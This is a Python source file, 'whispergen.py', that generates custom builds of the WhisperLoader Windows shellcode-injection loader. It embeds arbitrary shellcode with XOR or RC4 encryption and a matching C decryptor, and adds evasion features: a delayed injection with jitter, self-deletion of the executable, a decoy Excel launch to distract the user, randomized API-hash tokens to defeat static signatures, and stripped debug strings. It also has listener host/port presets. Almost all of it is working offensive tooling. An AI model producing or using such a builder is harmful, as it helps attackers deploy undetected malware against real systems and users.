#!/usr/bin/env python3
"""
whispergen.py - per-build variant generator for the WhisperLoader template.

Embeds a user-supplied shellcode payload into a fresh copy of the WhisperLoader
project, optionally encrypting it (XOR / RC4) with a C-side decryptor, and
toggles per-build behavior / heuristic / static-detection properties:
  behavior  : --encrypt, --name, --out, --build
  heuristic : --sleep, --self-delete, --strip-dbg
  static    : --randomize-hash-tokens, --no-rwx-reuse, --no-hardened-children, --slot

Stdlib only. The end artifact is a Windows .exe produced by msbuild via the
emitted build.ps1. Run --selftest for the built-in verification suite.
"""

import argparse
import hashlib
import json
import re
import secrets
import shutil
import struct
import subprocess
import sys
import tempfile
import uuid
from datetime import datetime, timezone
from pathlib import Path

TOOL_NAME = "whispergen"
TOOL_VERSION = "1.0"

_SCRIPT_DIR = Path(__file__).resolve().parent
TEMPLATE_DIR = _SCRIPT_DIR / "WhisperLoader"

# Reuse the template's own CRC-32B implementation - never duplicate the algorithm.
# dont_write_bytecode: the import must not drop a __pycache__ into the template repo.
sys.dont_write_bytecode = True
sys.path.insert(0, str(TEMPLATE_DIR / "WhisperLoader"))
from Crc32bHasher import crc32b, to_token  # noqa: E402

BANNER = r"""__        __   _ _   _ ___ ____  ___ ____  _____
\ \      / /__| | | | |_ _|  _ \|_ _/ ___|| ____|
 \ \ /\ / / _ \ | | | || || |_) || |\___ \|  _|
  \ V  V /  __/ | |_| || ||  _ < | | ___) | |___
   \_/\_/ \___|_|\___/___|_| \_\___|____/|_____|
"""

EPILOG = """\
flag groups:
  behavior   --encrypt, --name, --out, --build, --selftest, --decoy, --preset, --lhost, --lport
  heuristic  --sleep, --self-delete, --strip-dbg
  static     --randomize-hash-tokens, --no-rwx-reuse, --no-hardened-children, --slot

examples:
  python3 whispergen.py shellcode.bin --encrypt xor --name Lab-01 --sleep 3000 --self-delete
  python3 whispergen.py shellcode.bin --encrypt rc4 --strip-dbg --randomize-hash-tokens --slot teb-tls63
  python3 whispergen.py shellcode.bin --out ./beacon-gen --build
"""

# ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
# Payload encryption (Python side). Blob layout: [8-byte nonce][ciphertext].

MASK64 = 0xFFFFFFFFFFFFFFFF
LCG_MUL = 6364136223846793005
LCG_ADD = 1442695040888963407
NONCE_SIZE = 8
KEY_SIZE = 16


def xor_stream(data, key, nonce):
    # LCG keystream seeded with key[0:8] (u64-LE) ^ nonce; byte from state >> 33.
    s = struct.unpack("<Q", key[:8])[0] ^ struct.unpack("<Q", nonce)[0]
    out = bytearray(len(data))
    for i, b in enumerate(data):
        s = (s * LCG_MUL + LCG_ADD) & MASK64
        out[i] = b ^ ((s >> 33) & 0xFF)
    return bytes(out)


def xor_decrypt(blob, key):
    return xor_stream(blob[NONCE_SIZE:], key, blob[:NONCE_SIZE])  # stream: decrypt == encrypt


def rc4_crypt(data, keymat):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + keymat[i % len(keymat)]) & 0xFF
        S[i], S[j] = S[j], S[i]
    out = bytearray()
    i = j = 0
    for b in data:
        i = (i + 1) & 0xFF
        j = (j + S[i]) & 0xFF
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) & 0xFF])
    return bytes(out)


def rc4_encrypt(payload, key, nonce):
    return nonce + rc4_crypt(payload, key + nonce)


def rc4_decrypt(blob, key):
    return rc4_crypt(blob[NONCE_SIZE:], key + blob[:NONCE_SIZE])


def encrypt_payload(payload, cipher):
    if cipher == "plain":
        return payload, None, None
    key = secrets.token_bytes(KEY_SIZE)
    nonce = secrets.token_bytes(NONCE_SIZE)
    if cipher == "xor":
        blob = nonce + xor_stream(payload, key, nonce)
    else:
        blob = rc4_encrypt(payload, key, nonce)
    return blob, key, nonce

# ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
# C-side code fragments injected into the generated tree.

# pRtlMoveMemory lives in API_IMPORTS as a raw PVOID; call it through a typed cast.
RTLMOVE_CAST = """\
typedef VOID (NTAPI *fnRtlMoveMemoryH)(PVOID, PVOID, SIZE_T);
#define RtlMoveMemoryH(DST, SRC, LEN)   ((fnRtlMoveMemoryH)g_WinAPIs.pRtlMoveMemory)((DST), (SRC), (LEN))
"""

DECRYPTOR_XOR = """\
//
// whispergen: per-build payload decryption. Blob = [PAYLOAD_NONCE_SIZE nonce][ciphertext].
// On success *ppPlain (HeapAlloc'd, caller frees) / *pcbPlain hold the plaintext payload.
//
""" + RTLMOVE_CAST + """
static BOOL DecryptPayloadBlob(IN PBYTE pBlob, IN ULONG cbBlob, OUT PBYTE* ppPlain, OUT PULONG pcbPlain)
{
    ULONGLONG   ullNonce    = 0x00;
    ULONGLONG   ullKey      = 0x00;
    ULONGLONG   ullState    = 0x00;
    PBYTE       pPlain      = NULL;
    ULONG       cbPlain     = 0x00;
    ULONG       i           = 0x00;

    if (cbBlob < PAYLOAD_NONCE_SIZE)
        return FALSE;

    cbPlain = cbBlob - PAYLOAD_NONCE_SIZE;
    if (!(pPlain = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, cbPlain)))
    {
        DBG("[!] DecryptPayloadBlob: HeapAlloc Failed With Error: %lu", GetLastError());
        return FALSE;
    }

    // Keystream state = key-part-A (u64-LE) ^ nonce (u64-LE); LCG step per byte.
    RtlMoveMemoryH(&ullNonce, pBlob, sizeof(ULONGLONG));
    RtlMoveMemoryH(&ullKey, (PVOID)g_KeyPartA, sizeof(ULONGLONG));
    ullState = ullKey ^ ullNonce;

    for (i = 0; i < cbPlain; i++)
    {
        ullState = (ullState * 6364136223846793005ULL) + 1442695040888963407ULL;
        pPlain[i] = pBlob[PAYLOAD_NONCE_SIZE + i] ^ (UCHAR)((ullState >> 33) & 0xFF);
    }

    *ppPlain  = pPlain;
    *pcbPlain = cbPlain;
    return TRUE;
}
"""

DECRYPTOR_RC4 = """\
//
// whispergen: per-build payload decryption. Blob = [PAYLOAD_NONCE_SIZE nonce][ciphertext].
// KSA key material = key(16) || nonce(8). On success *ppPlain (HeapAlloc'd, caller
// frees) / *pcbPlain hold the plaintext payload.
//
""" + RTLMOVE_CAST + """
static BOOL DecryptPayloadBlob(IN PBYTE pBlob, IN ULONG cbBlob, OUT PBYTE* ppPlain, OUT PULONG pcbPlain)
{
    ULONGLONG   ullNonce        = 0x00;
    UCHAR       ucKeyMaterial[24] = { 0 };  // g_KeyPartA(8) || g_KeyPartB(8) || nonce(8)
    ULONG       S[256]          = { 0 };
    ULONG       uIdx            = 0x00;
    ULONG       uJ              = 0x00;
    ULONG       uTmp            = 0x00;
    PBYTE       pPlain          = NULL;
    ULONG       cbPlain         = 0x00;
    ULONG       i               = 0x00;

    if (cbBlob < PAYLOAD_NONCE_SIZE)
        return FALSE;

    cbPlain = cbBlob - PAYLOAD_NONCE_SIZE;
    if (!(pPlain = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, cbPlain)))
    {
        DBG("[!] DecryptPayloadBlob: HeapAlloc Failed With Error: %lu", GetLastError());
        return FALSE;
    }

    RtlMoveMemoryH(&ullNonce, pBlob, sizeof(ULONGLONG));
    RtlMoveMemoryH(ucKeyMaterial,      (PVOID)g_KeyPartA, 8);
    RtlMoveMemoryH(ucKeyMaterial + 8,  (PVOID)g_KeyPartB, 8);
    RtlMoveMemoryH(ucKeyMaterial + 16, &ullNonce, sizeof(ULONGLONG));

    // Standard RC4 KSA + PRGA.
    for (i = 0; i < 256; i++)
        S[i] = i;
    for (i = 0; i < 256; i++)
    {
        uJ = (uJ + S[i] + ucKeyMaterial[i % sizeof(ucKeyMaterial)]) & 0xFF;
        uTmp = S[i]; S[i] = S[uJ]; S[uJ] = uTmp;
    }
    uIdx = uJ = 0x00;
    for (i = 0; i < cbPlain; i++)
    {
        uIdx = (uIdx + 1) & 0xFF;
        uJ   = (uJ + S[uIdx]) & 0xFF;
        uTmp = S[uIdx]; S[uIdx] = S[uJ]; S[uJ] = uTmp;
        pPlain[i] = pBlob[PAYLOAD_NONCE_SIZE + i] ^ (UCHAR)S[(S[uIdx] + S[uJ]) & 0xFF];
    }

    *ppPlain  = pPlain;
    *pcbPlain = cbPlain;
    return TRUE;
}
"""

DECRYPTOR = {"xor": DECRYPTOR_XOR, "rc4": DECRYPTOR_RC4}

SELF_DELETE_FN = """\
//
// whispergen: shed the on-disk artifact immediately on run. Opens our own image
// with FILE_FLAG_DELETE_ON_CLOSE and holds the handle; the file is removed when
// the process exits and the last handle closes.
//
static VOID SelfDeleteExecutable()
{
    WCHAR   wszSelfPath[MAX_PATH]   = { 0 };

    if (!g_WinAPIs.pGetModuleFileNameW(NULL, wszSelfPath, MAX_PATH))
    {
        DBG("[!] SelfDelete: GetModuleFileNameW Failed");
        return;
    }

    g_hSelfDelete = g_WinAPIs.pCreateFileW(wszSelfPath, DELETE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                           NULL, OPEN_EXISTING, FILE_FLAG_DELETE_ON_CLOSE, NULL);
    if (g_hSelfDelete == INVALID_HANDLE_VALUE)
    {
        g_hSelfDelete = NULL;
        DBG("[!] SelfDelete: CreateFileW Failed (Error: %lu)", GetLastError());
        return;
    }

    DBG("[+] SelfDelete: Delete-On-Close Armed For %ws", wszSelfPath);
}


"""

DECOY_FN = """\
//
// whispergen: red-herring module - visibly open a decoy program before the
// injection choreography starts. ShellExecuteW resolves App Paths exactly like
// the Run dialog, so a bare "excel.exe" opens the real Excel; it runs as a
// normal, separate process - nothing is injected into it. A missing decoy is
// logged and ignored: it must never abort the run.
//
static VOID LaunchDecoyProgram()
{
    HMODULE         hShell32       = NULL;
    fnShellExecuteW pShellExecuteW = NULL;

    hShell32 = g_WinAPIs.pLoadLibraryA("shell32.dll");
    if (!hShell32)
    {
        DBG("[!] Decoy: LoadLibraryA(shell32.dll) Failed");
        return;
    }

    pShellExecuteW = (fnShellExecuteW)GetProcAddressH(hShell32, CRC32B_SHELLEXECUTEW);
    if (!pShellExecuteW)
    {
        DBG("[!] Decoy: GetProcAddressH(ShellExecuteW) Failed");
        return;
    }

    if ((ULONG_PTR)pShellExecuteW(NULL, L"open", DECOY_PROGRAM, NULL, NULL, SW_SHOWNORMAL) > 32)
        DBG("[+] Decoy: Launched %ws", DECOY_PROGRAM);
    else
        DBG("[!] Decoy: ShellExecuteW Failed (Error: %lu)", GetLastError());
}


"""

BUILD_PS1 = r"""# whispergen build script (generated) - run on Windows with Visual Studio 2022.
$ErrorActionPreference = "Stop"
$vswhere = Join-Path ${env:ProgramFiles(x86)} "Microsoft Visual Studio\Installer\vswhere.exe"
$msbuild = & $vswhere -latest -requires Microsoft.Component.MSBuild -find "MSBuild\**\Bin\MSBuild.exe" | Select-Object -First 1
if (-not $msbuild) { Write-Error "MSBuild.exe not found via vswhere."; exit 1 }
Write-Host "[*] Building @NAME@ (Release|x64) ..."
& $msbuild (Join-Path $PSScriptRoot "@NAME@.sln") /p:Configuration=Release /p:Platform=x64 /m
if ($LASTEXITCODE -ne 0) { Write-Error "Build failed."; exit 1 }
$exe = Join-Path $PSScriptRoot "x64\Release\@NAME@.exe"
if (Test-Path $exe) { Write-Host "[+] Build OK: $exe" } else { Write-Warning "Build reported success but exe not found: $exe" }
"""

# ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
# Edit helpers.


def sub(text, old, new, what, count=1):
    """Content-addressed replace that fails loudly if the template anchor drifted."""
    found = text.count(old)
    if found != count:
        raise RuntimeError(f"anchor '{what}': expected {count} occurrence(s), found {found}")
    return text.replace(old, new)


def hex_array_u8(data, per_line=16, indent="    "):
    rows = []
    for off in range(0, len(data), per_line):
        chunk = data[off:off + per_line]
        row = ", ".join(f"0x{b:02X}" for b in chunk)
        if off + per_line < len(data):
            row += ","
        rows.append(indent + row)
    return "\n".join(rows)


def read_text(path):
    # latin-1 round-trips any byte sequence losslessly (some headers are cp1252).
    return path.read_bytes().decode("latin-1")


def write_text(path, text):
    path.write_bytes(text.encode("latin-1"))


def hash_define(api_name, value):
    name = f"CRC32B_{to_token(api_name)}"
    return f"#define {name:<48}0x{value:08X}"

def decoy_program(program):
    """Validate + normalize a --decoy program; returns (program, C wide-string literal)."""
    if not program or program != program.strip() or any(ord(c) <= 31 or ord(c) > 126 for c in program):
        raise ValueError("must be non-empty printable ASCII, no newlines, no leading/trailing whitespace")
    if "/" not in program and "\\" not in program and "." not in program:
        program += ".exe"  # bare name: App Paths resolves it the way Win+R does
    return program, 'L"' + program.replace("\\", "\\\\").replace('"', '\\"') + '"'


# Upstream Maldev-Academy/WhisperLoader commit the vendored template was pinned at.
# Used when the template ships without .git (as in this repo); a live checkout reports its own HEAD.
TEMPLATE_COMMIT_PIN = {"full": "ee48e60089d861bf8f52f20d1311137360487d7e", "short": "ee48e60"}


def template_commit():
    try:
        full = subprocess.run(["git", "-C", str(TEMPLATE_DIR), "rev-parse", "HEAD"],
                              capture_output=True, text=True, check=True).stdout.strip()
        short = subprocess.run(["git", "-C", str(TEMPLATE_DIR), "rev-parse", "--short", "HEAD"],
                               capture_output=True, text=True, check=True).stdout.strip()
        return {"full": full, "short": short}
    except Exception:
        return TEMPLATE_COMMIT_PIN

# ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
# Generation.


# set by main() when --preset is used, recorded in the build manifest
PRESET_USED = (None, None, None)


def generate(payload, name, out, encrypt="xor", sleep_ms=0, self_delete=False, decoy=None,
             strip_dbg=False, randomize_tokens=False, no_rwx_reuse=False,
             no_hardened_children=False, slot="peb-spare", toolset="v145"):
    """Create a per-build WhisperLoader variant at `out`. Returns the build manifest dict."""
    out = Path(out)

    decoy_c = None
    if decoy is not None:  # "" must fail validation, not silently disable the decoy
        decoy, decoy_c = decoy_program(decoy)  # validate + C literal, before any file is written
    timestamp = datetime.now(timezone.utc)
    ts_compact = timestamp.strftime("%Y-%m-%d %H:%M:%SZ")

    # -- 1. output tree --------------------------------------------------------------------
    shutil.copytree(TEMPLATE_DIR, out, ignore=shutil.ignore_patterns(".git", "images", "*.png"))
    inner_old = out / "WhisperLoader"
    inner = out / name
    inner_old.rename(inner)
    (inner / "WhisperLoader.vcxproj").rename(inner / f"{name}.vcxproj")
    (inner / "WhisperLoader.vcxproj.filters").rename(inner / f"{name}.vcxproj.filters")
    (out / "WhisperLoader.sln").rename(out / f"{name}.sln")

    # -- 2. per-build GUIDs in .sln / .vcxproj ---------------------------------------------
    project_guid = str(uuid.uuid4()).upper()
    solution_guid = str(uuid.uuid4()).upper()
    old_guid = "{F3BE0B10-1D1E-4E28-B3FE-1386E4AB1DA1}"

    sln = read_text(out / f"{name}.sln")
    sln = sub(sln, f'= "WhisperLoader", "WhisperLoader\\WhisperLoader.vcxproj"',
              f'= "{name}", "{name}\\{name}.vcxproj"', "sln project entry")
    sln = sub(sln, old_guid, "{" + project_guid + "}", "sln project guid", count=9)
    sln = re.sub(r"SolutionGuid = \{[0-9A-Fa-f-]+\}", "SolutionGuid = {" + solution_guid + "}", sln)
    write_text(out / f"{name}.sln", sln)

    vcxproj = read_text(inner / f"{name}.vcxproj")
    vcxproj = sub(vcxproj,
                  "<ProjectGuid>{f3be0b10-1d1e-4e28-b3fe-1386e4ab1da1}</ProjectGuid>",
                  f"<ProjectGuid>{{{project_guid.lower()}}}</ProjectGuid>", "vcxproj ProjectGuid")
    vcxproj = sub(vcxproj, "<RootNamespace>RemoteGranularityApcInjection</RootNamespace>",
                  f"<RootNamespace>{re.sub(r'[^A-Za-z0-9_]', '_', name)}</RootNamespace>", "vcxproj RootNamespace")
    vcxproj = sub(vcxproj, "<PlatformToolset>v143</PlatformToolset>",
                  f"<PlatformToolset>{toolset}</PlatformToolset>", "PlatformToolset", count=4)
    # v145 (VS2026) no longer satisfies bare printf() calls from the default CRT set;
    # legacy_stdio_definitions.lib provides the legacy printf family definitions.
    vcxproj = sub(vcxproj,
                  "      <GenerateDebugInformation>true</GenerateDebugInformation>\n    </Link>",
                  "      <GenerateDebugInformation>true</GenerateDebugInformation>\n"
                  "      <AdditionalDependencies>legacy_stdio_definitions.lib;%(AdditionalDependencies)</AdditionalDependencies>\n"
                  "    </Link>", "Link AdditionalDependencies", count=4)
    write_text(inner / f"{name}.vcxproj", vcxproj)

    # -- 3. payload embed + encryption -------------------------------------------------------
    blob, key, nonce = encrypt_payload(payload, encrypt)
    encrypted = encrypt in ("xor", "rc4")

    main_c_path = inner / "Main.c"
    main_c = read_text(main_c_path)

    # 3a/3b/3d: replace the array, prepend per-build comment (+ key literals + decryptor).
    array_head = "static UCHAR x64CmdShellcode[] ="
    idx = main_c.index(array_head)
    end = main_c.index("};", idx) + 2

    header = f"// Payload embedded + encrypted by whispergen ({encrypt}, build {ts_compact})\n"
    if encrypted:
        header += ("static const UCHAR g_KeyPartA[8] =\n{\n" + hex_array_u8(key[:8], 8) + "\n};\n"
                   "static const UCHAR g_KeyPartB[8] =\n{\n" + hex_array_u8(key[8:], 8) + "\n};\n\n"
                   + DECRYPTOR[encrypt] + "\n")
    new_array = (header + array_head + "\n{\n" + hex_array_u8(blob) + "\n};")
    main_c = main_c[:idx] + new_array + main_c[end:]

    # Config defines (Main.c, right after the REUSE_RWX_REGIONS block).
    cfg_insert = ""
    if encrypted:
        cfg_insert += ("// whispergen: embedded payload layout\n"
                       "#define PAYLOAD_NONCE_SIZE 8\n"
                       "#define PAYLOAD_PLAIN_SIZE (sizeof(x64CmdShellcode) - PAYLOAD_NONCE_SIZE)\n\n")
    if sleep_ms > 0:
        cfg_insert += f"#define PRE_INJECT_SLEEP_MS {sleep_ms}\n\n"

    if decoy:
        cfg_insert += f"#define DECOY_PROGRAM {decoy_c}\n\n"
    if no_rwx_reuse:
        main_c = sub(main_c, "#define REUSE_RWX_REGIONS           TRUE",
                     "#define REUSE_RWX_REGIONS           FALSE", "REUSE_RWX_REGIONS toggle")
    if cfg_insert:
        anchor = f"#define REUSE_RWX_REGIONS           {'FALSE' if no_rwx_reuse else 'TRUE'}\n"
        main_c = sub(main_c, anchor, anchor + "\n" + cfg_insert, "config defines anchor")
    if no_hardened_children:
        main_c = sub(main_c, "#define SPAWN_HARDENED_CHILDREN TRUE",
                     "#define SPAWN_HARDENED_CHILDREN FALSE", "SPAWN_HARDENED_CHILDREN toggle")

    # 3c: rewire the wrap sites (encrypted builds only).
    if encrypted:
        main_c = sub(main_c,
                     "    int         iExitCode                       = -1;\n\n    if (argc < 13)",
                     "    int         iExitCode                       = -1;\n"
                     "    PBYTE       pPlainPayload                   = NULL;\n"
                     "    ULONG       cbPlainPayload                  = 0x00;\n\n"
                     "    if (argc < 13)", "Writer locals")

        main_c = sub(main_c,
                     "    // Emit the restore stub (seeds both data slots in one shot) and append the payload.",
                     "    if (!DecryptPayloadBlob((PBYTE)x64CmdShellcode, (ULONG)sizeof(x64CmdShellcode), &pPlainPayload, &cbPlainPayload))\n"
                     "    {\n"
                     "        DBG(\"[!] Writer: DecryptPayloadBlob Failed\");\n"
                     "        goto _END_OF_FUNC;\n"
                     "    }\n\n"
                     "    // Emit the restore stub (seeds both data slots in one shot) and append the payload.",
                     "Writer decrypt call")

        main_c = sub(main_c,
                     "    uWrappedSize = (ULONG)sizeof(g_RestoreStubTemplate) + (ULONG)sizeof(x64CmdShellcode) + (ULONG)sizeof(ULONG_PTR);",
                     "    uWrappedSize = (ULONG)sizeof(g_RestoreStubTemplate) + (ULONG)PAYLOAD_PLAIN_SIZE + (ULONG)sizeof(ULONG_PTR);",
                     "wrap sizing (grandparent + writer)", count=2)

        main_c = sub(main_c,
                     "    RtlCopyMemory(pWrappedPayload + sizeof(g_RestoreStubTemplate), x64CmdShellcode, sizeof(x64CmdShellcode));",
                     "    RtlCopyMemory(pWrappedPayload + sizeof(g_RestoreStubTemplate), pPlainPayload, cbPlainPayload);",
                     "Writer copy")

        main_c = sub(main_c,
                     "        (ULONG)sizeof(g_RestoreStubTemplate), (ULONG)sizeof(x64CmdShellcode), (ULONG)sizeof(ULONG_PTR), uWrappedSize);",
                     "        (ULONG)sizeof(g_RestoreStubTemplate), (ULONG)PAYLOAD_PLAIN_SIZE, (ULONG)sizeof(ULONG_PTR), uWrappedSize);",
                     "Writer DBG size log 1")

        main_c = sub(main_c,
                     "    *(ULONG_PTR*)(pWrappedPayload + sizeof(g_RestoreStubTemplate) + sizeof(x64CmdShellcode)) = uShellcodeEntry;",
                     "    *(ULONG_PTR*)(pWrappedPayload + sizeof(g_RestoreStubTemplate) + PAYLOAD_PLAIN_SIZE) = uShellcodeEntry;",
                     "Writer tail pointer write")

        main_c = sub(main_c,
                     "        (PVOID)uShellcodeEntry, (ULONG)(sizeof(g_RestoreStubTemplate) + sizeof(x64CmdShellcode)));",
                     "        (PVOID)uShellcodeEntry, (ULONG)(sizeof(g_RestoreStubTemplate) + PAYLOAD_PLAIN_SIZE));",
                     "Writer DBG size log 2")

        main_c = sub(main_c,
                     "_END_OF_FUNC:\n    if (pWrappedPayload)\n        HeapFree(GetProcessHeap(), 0x00, pWrappedPayload);",
                     "_END_OF_FUNC:\n    if (pPlainPayload)\n        HeapFree(GetProcessHeap(), 0x00, pPlainPayload);\n"
                     "    if (pWrappedPayload)\n        HeapFree(GetProcessHeap(), 0x00, pWrappedPayload);",
                     "Writer cleanup")

    # -- 4/5. sleep + self-delete modules ---------------------------------------------------
    resolves = ""
    if sleep_ms > 0:
        resolves += f"    RESOLVE_IMPORT(hKernel32Module, {'pSleep,':<31}CRC32B_{to_token('Sleep')});\n"
    if self_delete:
        resolves += (f"    RESOLVE_IMPORT(hKernel32Module, {'pCreateFileW,':<31}CRC32B_{to_token('CreateFileW')});\n"
                     f"    RESOLVE_IMPORT(hKernel32Module, {'pGetModuleFileNameW,':<31}CRC32B_{to_token('GetModuleFileNameW')});\n")
    if decoy:
        resolves += f"    RESOLVE_IMPORT(hKernel32Module, {'pLoadLibraryA,':<31}CRC32B_{to_token('LoadLibraryA')});\n"
    if resolves:
        anchor = "    RESOLVE_IMPORT(hKernel32Module, pGetThreadDescription,         CRC32B_GETTHREADDESCRIPTION);\n"
        main_c = sub(main_c, anchor, anchor + resolves, "RESOLVE_IMPORT kernel32 anchor")

    # Grandparent first statements: decoy first, then self-delete, then sleep+jitter.
    gp_pre = ""
    if decoy:
        gp_pre += "    LaunchDecoyProgram();\n"
    if self_delete:
        gp_pre += "    SelfDeleteExecutable();\n"
    if sleep_ms > 0:
        gp_pre += "    g_WinAPIs.pSleep(PRE_INJECT_SLEEP_MS + (ULONG)(__rdtsc() & 0x0FFF));\n"
    if gp_pre:
        anchor = "    int     iExitCode                       = -1;\n\n    // Size the scanner's"
        main_c = sub(main_c, anchor,
                     "    int     iExitCode                       = -1;\n\n" + gp_pre + "\n    // Size the scanner's",
                     "Grandparent first statements")

    if self_delete:
        main_c = sub(main_c, "TP_INJECT_TARGET    g_tpInjectTarget    = { 0 };",
                     "TP_INJECT_TARGET    g_tpInjectTarget    = { 0 };\n"
                     "static HANDLE       g_hSelfDelete       = NULL;",
                     "globals")
        main_c = sub(main_c, "static int GrandparentMain(IN LPCWSTR pwszSelfNtPath, IN LPCWSTR pwszSelfWin32Path)",
                     SELF_DELETE_FN + "static int GrandparentMain(IN LPCWSTR pwszSelfNtPath, IN LPCWSTR pwszSelfWin32Path)",
                     "SelfDeleteExecutable placement")

    if decoy:
        main_c = sub(main_c, "static int GrandparentMain(IN LPCWSTR pwszSelfNtPath, IN LPCWSTR pwszSelfWin32Path)",
                     DECOY_FN + "static int GrandparentMain(IN LPCWSTR pwszSelfNtPath, IN LPCWSTR pwszSelfWin32Path)",
                     "LaunchDecoyProgram placement")

    write_text(main_c_path, main_c)

    # Common.h: hash defines, typedefs, API_IMPORTS fields, scratch-slot toggle.
    common_h_path = inner / "Common.h"
    common_h = read_text(common_h_path)

    defines = ""
    typedefs = ""
    fields = ""
    if sleep_ms > 0:
        defines += hash_define("Sleep", crc32b(b"Sleep", fold_case=False)) + "\n"
        typedefs += ("typedef VOID (WINAPI *fnSleep)(\n"
                     "    IN DWORD                    dwMilliseconds\n"
                     ");\n\n")
        fields += f"    {'fnSleep':<35} pSleep;\n"
    if self_delete:
        defines += (hash_define("CreateFileW", crc32b(b"CreateFileW", fold_case=False)) + "\n"
                    + hash_define("GetModuleFileNameW", crc32b(b"GetModuleFileNameW", fold_case=False)) + "\n")
        typedefs += ("typedef HANDLE (WINAPI *fnCreateFileW)(\n"
                     "    IN LPCWSTR                  lpFileName,\n"
                     "    IN DWORD                    dwDesiredAccess,\n"
                     "    IN DWORD                    dwShareMode,\n"
                     "    IN LPSECURITY_ATTRIBUTES    lpSecurityAttributes,\n"
                     "    IN DWORD                    dwCreationDisposition,\n"
                     "    IN DWORD                    dwFlagsAndAttributes,\n"
                     "    IN HANDLE                   hTemplateFile\n"
                     ");\n\n"
                     "typedef DWORD (WINAPI *fnGetModuleFileNameW)(\n"
                     "    IN HMODULE                  hModule,\n"
                     "    OUT LPWSTR                  lpFilename,\n"
                     "    IN DWORD                    nSize\n"
                     ");\n\n")
        fields += (f"    {'fnCreateFileW':<35} pCreateFileW;\n"
                   f"    {'fnGetModuleFileNameW':<35} pGetModuleFileNameW;\n")

    if decoy:
        defines += (hash_define("LoadLibraryA", crc32b(b"LoadLibraryA", fold_case=False)) + "\n"
                    + hash_define("ShellExecuteW", crc32b(b"ShellExecuteW", fold_case=False)) + "\n")
        typedefs += ("typedef HMODULE (WINAPI *fnLoadLibraryA)(\n"
                     "    IN LPCSTR                   lpLibFileName\n"
                     ");\n\n"
                     "typedef HINSTANCE (WINAPI *fnShellExecuteW)(\n"
                     "    IN HWND                     hwnd,\n"
                     "    IN LPCWSTR                  lpOperation,\n"
                     "    IN LPCWSTR                  lpFile,\n"
                     "    IN LPCWSTR                  lpParameters,\n"
                     "    IN LPCWSTR                  lpDirectory,\n"
                     "    IN INT                      nShowCmd\n"
                     ");\n\n")
        fields += f"    {'fnLoadLibraryA':<35} pLoadLibraryA;\n"

    if defines:
        anchor = hash_define("TpReleaseJobNotification", 0x26F75542) + "\n"
        common_h = sub(common_h, anchor, anchor + defines + "\n", "Common.h hash define block")
    if typedefs:
        anchor = "DWORD GetTppIopCleanupGroupMemberVFuncsRva   (IN HMODULE hNtdllModule);"
        common_h = sub(common_h, anchor, typedefs + anchor, "Common.h typedef zone")
    if fields:
        anchor = "    PVOID                              pGetThreadDescription;\n"
        common_h = sub(common_h, anchor, anchor + fields, "API_IMPORTS kernel32 fields")

    # -- 7. scratch-slot toggle --------------------------------------------------------------
    if slot != "peb-spare":
        opt1_keys = ("offsetof(PEB, SpareUlongs)", "C_ASSERT(sizeof(((PEB*)0)->SpareUlongs)")
        opt2_keys = ("offsetof(PEB, PostProcessInitRoutine)",
                     "C_ASSERT(sizeof(((PEB*)0)->PostProcessInitRoutine)")
        opt3_keys = ("#define TEB_SCRATCH_SLOT_IDX", "#define TEB_SCRATCH_SLOT_OFFSET",
                     "C_ASSERT(TEB_SCRATCH_SLOT_IDX")
        enable = opt2_keys if slot == "peb-ppir" else opt3_keys
        lines = common_h.split("\n")
        for n, ln in enumerate(lines):
            if any(k in ln for k in opt1_keys):
                lines[n] = "//" + ln          # default OPTION 1 off
            elif ln.startswith("//") and any(k in ln for k in enable):
                lines[n] = ln[2:]             # chosen OPTION on
        common_h = "\n".join(lines)
    if defines or typedefs or fields or slot != "peb-spare":
        write_text(common_h_path, common_h)

    # -- 8. strip-dbg ------------------------------------------------------------------------
    dbg_path = inner / "DbgMacros.h"
    if strip_dbg:
        dbg = read_text(dbg_path)
        dbg = sub(dbg, "#define _DBG_FORCE",
                  "// #define _DBG_FORCE (stripped by whispergen)", "_DBG_FORCE toggle")
        write_text(dbg_path, dbg)

    # -- 6. hash-token randomization (after all inserts so new defines are renamed too) ------
    if randomize_tokens:
        token_re = re.compile(r"\bCRC32B_[A-Z0-9_]+\b")
        mapping = {}

        def rename(m):
            tok = m.group(0)
            if tok not in mapping:
                mapping[tok] = f"CRC32B_{secrets.token_hex(2).upper()}_{tok[len('CRC32B_'):]}"
            return mapping[tok]

        for f in sorted(inner.glob("*.c")) + sorted(inner.glob("*.h")):
            write_text(f, token_re.sub(rename, read_text(f)))

    # -- 9. build manifest + build.ps1 -------------------------------------------------------
    manifest = {
        "tool": TOOL_NAME,
        "tool_version": TOOL_VERSION,
        "timestamp": timestamp.isoformat(timespec="seconds"),
        "template_commit": template_commit(),
        "name": name,
        "encrypt": encrypt,
        "key_hex": key.hex() if key else None,
        "nonce_hex": nonce.hex() if nonce else None,
        "payload_sha256": hashlib.sha256(payload).hexdigest(),
        "payload_size": len(payload),
        "preset": PRESET_USED[0],
        "lhost": PRESET_USED[1],
        "lport": PRESET_USED[2],
        "flags": {
            "sleep_ms": sleep_ms,
            "self_delete": self_delete,
            "decoy": decoy,
            "strip_dbg": strip_dbg,
            "randomize_hash_tokens": randomize_tokens,
            "no_rwx_reuse": no_rwx_reuse,
            "no_hardened_children": no_hardened_children,
            "slot": slot,
            "toolset": toolset,
        },
    }
    (out / "build-manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    (out / "build.ps1").write_bytes(BUILD_PS1.replace("@NAME@", name).encode("ascii"))

    return manifest


def run_build(out):
    ps = shutil.which("powershell.exe") or shutil.which("powershell")
    if ps is None:
        print(f"[!] --build needs Windows/msbuild — run build.ps1 in {out} on a Windows box")
        return
    rc = subprocess.run([ps, "-ExecutionPolicy", "Bypass", "-File", "build.ps1"], cwd=out).returncode
